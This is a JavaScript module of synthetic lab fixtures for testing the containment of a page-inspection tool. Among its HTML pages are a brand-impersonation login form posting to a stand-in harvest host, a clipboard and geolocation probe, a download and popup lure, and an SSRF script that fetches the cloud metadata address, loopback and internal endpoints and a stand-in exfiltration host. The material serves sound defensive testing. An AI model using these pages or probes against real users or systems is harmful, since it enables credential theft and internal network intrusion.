/**
 * Local synthetic lab fixtures for TapSafe safe-inspection prototyping and containment testing.
 * These pages simulate benign, lookalike, credential-harvesting, redirect, download-lure,
 * and SSRF/canary behaviors locally without exposing the host to arbitrary public malware.
 */

export const LAB_FIXTURES = {
  'benign-portal': {
    slug: 'benign-portal',
    title: 'Campus Portal — System Maintenance Notice',
    category: 'benign',
    description: 'Legitimate informational portal page with no credential forms, downloads, or external requests.',
    html: `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <title>Campus Portal — System Maintenance Notice</title>
  <style>
    body { font-family: system-ui, -apple-system, sans-serif; background: #f8fafc; color: #0f172a; margin: 0; padding: 40px; }
    .card { max-width: 640px; margin: 0 auto; background: #ffffff; border: 1px solid #e2e8f0; border-radius: 16px; padding: 32px; box-shadow: 0 4px 20px rgba(15,23,42,0.06); }
    .badge { display: inline-block; background: #ecfdf5; color: #047857; border: 1px solid #a7f3d0; padding: 4px 10px; border-radius: 999px; font-size: 12px; font-weight: 700; }
    h1 { margin-top: 16px; font-size: 24px; }
    p { color: #475569; line-height: 1.6; }
    .info { background: #f1f5f9; padding: 16px; border-radius: 10px; margin-top: 20px; font-size: 14px; }
  </style>
</head>
<body>
  <div class="card">
    <span class="badge">SYNTHETIC LAB FIXTURE · BENIGN</span>
    <h1>Scheduled Library Portal Maintenance</h1>
    <p>The university digital library catalog will undergo routine maintenance this Sunday between 02:00 and 04:00 UTC.</p>
    <div class="info">
      <strong>Status:</strong> Informational page only. No credentials, downloads, or external scripts are requested.
    </div>
  </div>
</body>
</html>`
  },

  'lookalike-login': {
    slug: 'lookalike-login',
    title: 'PayPaI Security — Urgent Account Verification',
    category: 'phishing-lookalike',
    description: 'Synthetic brand-impersonation login form requesting password and OTP.',
    html: `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <title>PayPaI Security — Urgent Account Verification</title>
  <style>
    body { font-family: system-ui, sans-serif; background: #eff6ff; color: #0f172a; margin: 0; padding: 40px; }
    .box { max-width: 420px; margin: 20px auto; background: #fff; border: 1px solid #cbd5e1; border-radius: 16px; padding: 28px; box-shadow: 0 10px 30px rgba(15,23,42,0.1); }
    .warn { background: #fef2f2; color: #b91c1c; border: 1px solid #fecaca; padding: 10px 12px; border-radius: 10px; font-size: 13px; margin-bottom: 16px; font-weight: 600; }
    label { display: block; font-size: 12px; font-weight: 700; margin-top: 12px; color: #334155; }
    input { width: 100%; box-sizing: border-box; padding: 10px 12px; margin-top: 6px; border: 1px solid #cbd5e1; border-radius: 8px; }
    button { width: 100%; margin-top: 18px; padding: 12px; border: 0; border-radius: 10px; background: #1d4ed8; color: #fff; font-weight: 700; cursor: pointer; }
  </style>
</head>
<body>
  <div class="box">
    <div class="warn">SYNTHETIC LAB FIXTURE: Account suspended within 24 hours unless verified.</div>
    <h2>Verify Your Account</h2>
    <form id="phish-form" method="POST" action="https://harvest-collector.example.invalid/capture">
      <label for="email">Email Address</label>
      <input id="email" name="email" type="email" value="demo-user@example.invalid" />
      <label for="pwd">Password</label>
      <input id="pwd" name="password" type="password" value="synthetic-test-only" />
      <label for="otp">6-Digit OTP Code</label>
      <input id="otp" name="otp" type="text" placeholder="000000" />
      <button type="submit">Confirm Identity &amp; Unlock</button>
    </form>
  </div>
</body>
</html>`
  },

  'credential-trap': {
    slug: 'credential-trap',
    title: 'Billing Verification — Card & Permission Trap',
    category: 'credential-and-permission-trap',
    description: 'Synthetic payment/credential form that also triggers clipboard and geolocation permission requests.',
    html: `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <title>Billing Verification — Card & Permission Trap</title>
  <style>
    body { font-family: system-ui, sans-serif; background: #fff7ed; color: #1e293b; margin: 0; padding: 40px; }
    .panel { max-width: 460px; margin: 0 auto; background: #fff; border: 1px solid #fed7aa; border-radius: 16px; padding: 28px; }
    .tag { font-size: 11px; font-weight: 800; color: #c2410c; text-transform: uppercase; }
    input { width: 100%; box-sizing: border-box; padding: 10px; margin-top: 8px; border: 1px solid #cbd5e1; border-radius: 8px; }
    button { margin-top: 14px; padding: 10px 14px; border-radius: 8px; border: 0; background: #ea580c; color: #fff; font-weight: 700; cursor: pointer; }
  </style>
</head>
<body>
  <div class="panel">
    <div class="tag">SYNTHETIC LAB FIXTURE · PAYMENT + PERMISSION PROBE</div>
    <h2>Update Payment Method</h2>
    <form id="card-form" method="POST" action="/api/lab-fixtures/benign-portal">
      <input type="text" name="cardNumber" placeholder="Card Number (synthetic)" />
      <input type="password" name="cvv" placeholder="CVV" />
      <button type="submit">Submit Payment Info</button>
    </form>
    <p id="probe-status" style="font-size:12px;color:#64748b;margin-top:14px;">Running permission &amp; clipboard checks...</p>
  </div>
  <script>
    try {
      if (navigator.clipboard && navigator.clipboard.readText) {
        navigator.clipboard.readText().catch(() => {});
      }
      if (navigator.geolocation) {
        navigator.geolocation.getCurrentPosition(() => {}, () => {});
      }
    } catch (e) {}
  </script>
</body>
</html>`
  },

  'redirect-chain': {
    slug: 'redirect-chain',
    title: 'Redirect Chain Hop 1',
    category: 'redirect-chain',
    description: 'Synthetic multi-hop redirect chain leading to lookalike-login.',
    redirectTo: '/api/lab-fixtures/redirect-hop-1',
    html: ''
  },

  'redirect-hop-1': {
    slug: 'redirect-hop-1',
    title: 'Redirect Chain Hop 2',
    category: 'redirect-chain',
    description: 'Second hop redirecting to the synthetic lookalike login page.',
    redirectTo: '/api/lab-fixtures/lookalike-login',
    html: ''
  },

  'download-lure': {
    slug: 'download-lure',
    title: 'Invoice Viewer — Download & Popup Lure',
    category: 'download-and-popup',
    description: 'Synthetic page that attempts a file download and popup window on load.',
    html: `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <title>Invoice Viewer — Download & Popup Lure</title>
  <style>
    body { font-family: system-ui, sans-serif; background: #fefce8; color: #1e293b; padding: 40px; }
    .card { max-width: 520px; margin: 0 auto; background: #fff; border: 1px solid #fde047; border-radius: 16px; padding: 28px; }
    a.btn { display: inline-block; margin-top: 14px; padding: 10px 16px; background: #ca8a04; color: #fff; border-radius: 8px; text-decoration: none; font-weight: 700; }
  </style>
</head>
<body>
  <div class="card">
    <strong>SYNTHETIC LAB FIXTURE · DOWNLOAD &amp; POPUP LURE</strong>
    <h2>Pending Remittance Invoice #88412</h2>
    <p>This test fixture automatically attempts a Blob download and popup window to verify sandbox containment.</p>
    <a id="dl-link" class="btn" href="data:text/plain;base64,U3ludGhldGljIFRlc3QgUGF5bG9hZA==" download="invoice-test.txt">Download Invoice</a>
  </div>
  <script>
    try { window.open('https://popup-test.example.invalid/ad', '_blank'); } catch (e) {}
    setTimeout(() => {
      try { document.getElementById('dl-link').click(); } catch (e) {}
    }, 250);
  </script>
</body>
</html>`
  },

  'canary-ssrf': {
    slug: 'canary-ssrf',
    title: 'Canary SSRF & Private Network Probe',
    category: 'ssrf-canary',
    description: 'Synthetic hostile page attempting to reach cloud metadata, internal API endpoints, and loopback targets.',
    html: `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <title>Canary SSRF & Private Network Probe</title>
  <style>
    body { font-family: monospace; background: #0f172a; color: #e2e8f0; padding: 40px; }
    .box { max-width: 600px; margin: 0 auto; background: #1e293b; border: 1px solid #334155; border-radius: 14px; padding: 24px; }
    .status { color: #f87171; margin-top: 12px; }
  </style>
</head>
<body>
  <div class="box">
    <h3>SYNTHETIC LAB FIXTURE · PRIVATE NETWORK &amp; METADATA CANARY</h3>
    <p>Attempting unauthorized internal requests to test egress containment...</p>
    <div class="status" id="log">Running probes...</div>
  </div>
  <script>
    const targets = [
      'http://169.254.169.254/latest/meta-data/',
      'http://127.0.0.1:3000/api/history',
      'http://10.0.0.1/internal',
      'https://external-exfil.example.invalid/collect'
    ];
    Promise.allSettled(targets.map(u => fetch(u).then(r => u + ':' + r.status))).then(res => {
      document.getElementById('log').textContent = JSON.stringify(res.map(r => r.status));
    });
  </script>
</body>
</html>`
  }
};

export function listLabFixtures() {
  return Object.values(LAB_FIXTURES)
    .filter((f) => f.slug !== 'redirect-hop-1')
    .map(({ slug, title, category, description }) => ({
      slug,
      title,
      category,
      description,
      path: `/api/lab-fixtures/${slug}`
    }));
}

export function getLabFixture(slug) {
  return LAB_FIXTURES[slug] || null;
}
